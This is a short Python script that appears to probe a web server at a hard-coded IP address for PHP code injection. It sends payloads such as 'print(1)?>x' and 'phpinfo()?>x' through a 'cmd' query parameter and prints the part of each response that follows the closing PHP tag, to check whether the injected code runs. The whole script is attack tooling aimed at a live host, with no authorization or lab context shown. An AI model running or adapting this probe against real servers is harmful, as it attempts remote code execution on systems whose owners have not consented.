import urllib.request, urllib.parse
T="http://211.103.180.146:34520/"
def run(v, label=""):
    url=T+"?cmd="+urllib.parse.quote(v, safe="")
    try:
        r=urllib.request.urlopen(url, timeout=25); b=r.read()
    except Exception as e:
        print(f"[{label}] ERR {e}"); return b""
    tail=b.split(b"?>")[-1]
    print(f"[{label}] len={len(b)} tail_len={len(tail)}")
    print("   " + tail[:400].decode('utf-8','replace').replace("\n"," | ")[:400])
    return tail

run("print(1)?>x", "A print(1) then ?>")
run("phpinfo()?>x", "B phpinfo()")
